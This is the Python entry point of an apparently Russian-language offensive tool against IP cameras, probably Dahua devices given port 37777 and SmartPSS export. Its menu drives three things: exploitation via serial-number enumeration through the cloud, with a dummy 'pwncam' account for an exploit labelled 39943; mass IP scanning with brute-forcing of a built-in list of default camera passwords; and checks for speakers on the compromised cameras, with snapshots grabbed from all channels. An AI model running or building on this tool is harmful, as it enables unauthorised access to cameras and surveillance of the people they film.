import sys

from . import brute, config, exploit, prefix, speakers, ui

BANNER = """
?88,.d88b, ?88   d8P  d8P  88bd88b  d8888b d888b8b    88bd8b,d88b
`?88'  ?88 d88  d8P' d8P'  88P' ?8bd8P' `Pd8P' ?88    88P'`?8P'?8b
  88b  d8P ?8b ,88b ,88'  d88   88P88b    88b  ,88b  d88  d88  88P
  888888P' `?888P'888P'  d88'   88b`?888P'`?88P'`88bd88' d88'  88b
  88P'
 d88
 ?8P"""

def main() -> int:
    try:
        while True:
            ui.say(BANNER)
            choice = ui.Menu("что делаем?", [
                ("1", "поиск по уязвимостям (серийники через облако)"),
                ("2", "скан по IP и брут"),
                ("3", "проверка на динамики"),
                ("0", "выход"),
            ]).show()
            if choice == "0":
                return 0
            if choice == "1":
                mode_exploit()
            elif choice == "2":
                mode_asleep()
            elif choice == "3":
                mode_speakers()
            else:
                ui.err("нет такого пункта")
    except (KeyboardInterrupt, EOFError):
        ui.say()
        ui.warn("прервано")
    return 0

def mode_exploit() -> None:
    ui.say()
    ui.say("— поиск по уязвимостям —")
    ui.step("файл: серийники или их 10-символьные префиксы; префиксы перебираются")
    ui.step("полный серийник (18 знаков) берётся как есть, обрезок от 10 знаков — как префикс")
    source = ui.ask_path("файл с серийниками или префиксами")
    if not source:
        ui.err("файл не выбран")
        return
    exact, prefixes = prefix.task_from_file(source)
    if not exact and not prefixes:
        ui.err("в файле нет ни серийников, ни префиксов")
        return
    ui.ok("полных серийников: %d, префиксов: %d" % (len(exact), len(prefixes)))

    limit = 0
    if prefixes:
        limit = ui.ask_int("сколько хвостов перебирать на префикс (макс. %d)" % prefix.MAX_SUFFIX,
                           prefix.MAX_SUFFIX)
        ui.step("кандидатов на префикс: %d" % min(limit, prefix.MAX_SUFFIX))

    opts = {
        "out": ui.ask("папка результатов", config.out_dir()),
        "threads": ui.ask_int("потоков в работе", 8),
        "check_workers": ui.ask_int("потоков онлайн-чека", 16),
        "check_timeout": 2.0,
        "suffix_limit": limit or prefix.MAX_SUFFIX,
        "timeout": float(ui.ask_int("таймаут соединения, сек", int(config.CONNECT_TIMEOUT))),
        "snaps": ui.ask_bool("делать снапшоты"),
        "all": ui.ask_bool("снапшоты со всех каналов"),
        "xml": ui.ask_bool("писать import XML для SmartPSS"),
        "resume": ui.ask_bool("продолжить прерванный прогон"),
        "creds": config.TYPE1_CREDS,
        "type1_max": ui.ask_int("сколько паролей из списка пробовать на серийник", 10),
    }
    cred_file = ui.ask("свой список login:password (пусто — встроенный)")
    if cred_file:
        opts["creds"] = load_creds(cred_file) or config.TYPE1_CREDS
    dummy = ui.ask("dummy-юзер для 39943 (login:password)", "pwncam:pwnc4mpass")
    login, _, password = dummy.partition(":")
    opts["dummy"] = (login or "pwncam", password or "pwnc4mpass")

    ui.say()
    ui.say("серийников %d, префиксов %d, потоков %d, чек %d, снапшоты %s, xml %s"
           % (len(exact), len(prefixes), opts["threads"], opts["check_workers"],
              "да" if opts["snaps"] else "нет", "да" if opts["xml"] else "нет"))
    if not ui.press_enter("запускаем"):
        return
    exploit.run(exact, prefixes, opts)

def mode_asleep() -> None:
    ui.say()
    ui.say("— скан по IP и брут —")
    ui.step("файл: IP, CIDR (192.168.1.0/24) или диапазон (192.168.1.1-192.168.1.50)")
    source = ui.ask_path("файл с целями")
    if not source:
        ui.err("файл не выбран")
        return
    targets = brute.load_targets(source)
    if not targets:
        ui.err("цели не разобраны")
        return
    ui.ok("адресов: %d" % len(targets))

    ports_raw = ui.ask("порты через запятую", "37777")
    ports = [int(p) for p in ports_raw.replace(" ", "").split(",") if p.isdigit()]
    if not ports:
        ui.err("нет портов")
        return

    wordlist = ui.ask("свой словарь login:password (пусто — встроенный)")
    combos = load_creds(wordlist) if wordlist else []
    if not combos:
        combos = default_combos()

    opts = {
        "out": ui.ask("папка результатов", config.out_dir()),
        "targets": targets,
        "ports": ports,
        "scan_workers": ui.ask_int("потоков скана", 500),
        "threads": ui.ask_int("потоков брута", 60),
        "timeout": float(ui.ask_int("таймаут соединения, сек", 4)),
        "snaps": ui.ask_bool("делать снапшоты"),
        "all": ui.ask_bool("снапшоты со всех каналов"),
        "xml": ui.ask_bool("писать import XML"),
        "resume": ui.ask_bool("продолжить прерванный прогон"),
        "combos": combos,
    }

    ui.say()
    ui.say("адресов %d, портов %d, пар в словаре %d, потоков брута %d"
           % (len(targets), len(ports), len(combos), opts["threads"]))
    if not ui.ask_bool("запускаем?", True):
        return
    brute.run(opts)

def mode_speakers() -> None:
    ui.say()
    ui.say("— проверка на динамики —")
    db = speakers.load_db()
    ui.ok("моделей в базе: %d (вшита в скрипт)" % len(db))

    while True:
        ui.step("файл или папка: наш results.csv (облако и брут) или выгрузка asleep")
        source = ui.ask_path("файл или папка с результатами")
        if not source:
            ui.err("файл не выбран")
            return
        cameras = speakers.load_cameras(source)
        if not cameras:
            ui.err("камеры не разобраны")
            return
        ui.ok("камер в источнике: %d" % len(cameras))

        ui.say()
        if ui.press_enter("запускаем"):
            speakers.report(speakers.run(cameras, db))

        ui.say()
        choice = ui.Menu("что дальше?", [
            ("0", "вернуться в меню"),
            ("1", "проверить ещё раз"),
        ]).show()
        if choice != "1":
            return
        ui.say()

def load_creds(path: str) -> list[tuple[str, str]]:
    out = []
    try:
        with open(path, encoding="utf-8") as fh:
            for raw in fh:
                line = raw.strip()
                if not line or line.startswith("#"):
                    continue
                if ":" in line:
                    login, _, password = line.partition(":")
                    out.append((login, password))
                else:
                    out.append(("admin", line))
    except OSError as exc:
        ui.err("словарь не прочитан: %s" % exc)
    return out

def default_combos() -> list[tuple[str, str]]:
    per_login = {
        "admin": ["admin", "admin123", "123456", "888888"],
        "666666": ["666666", "888888", "admin", "123456"],
        "888888": ["888888", "666666", "admin", "123456"],
        "default": ["tluafed", "default", "admin", "123456"],
        "111111": ["111111", "admin", "123456", "888888"],
        "user": ["user", "admin", "123456", "888888"],
        "root": ["root", "admin", "12345", "888888"],
    }
    combos: list[tuple[str, str]] = []
    seen: set[tuple[str, str]] = set()
    for round_index in range(4):
        for login, passwords in per_login.items():
            if round_index >= len(passwords):
                continue
            pair = (login, passwords[round_index])
            if pair not in seen:
                seen.add(pair)
                combos.append(pair)
    return combos

if __name__ == "__main__":
    sys.exit(main())
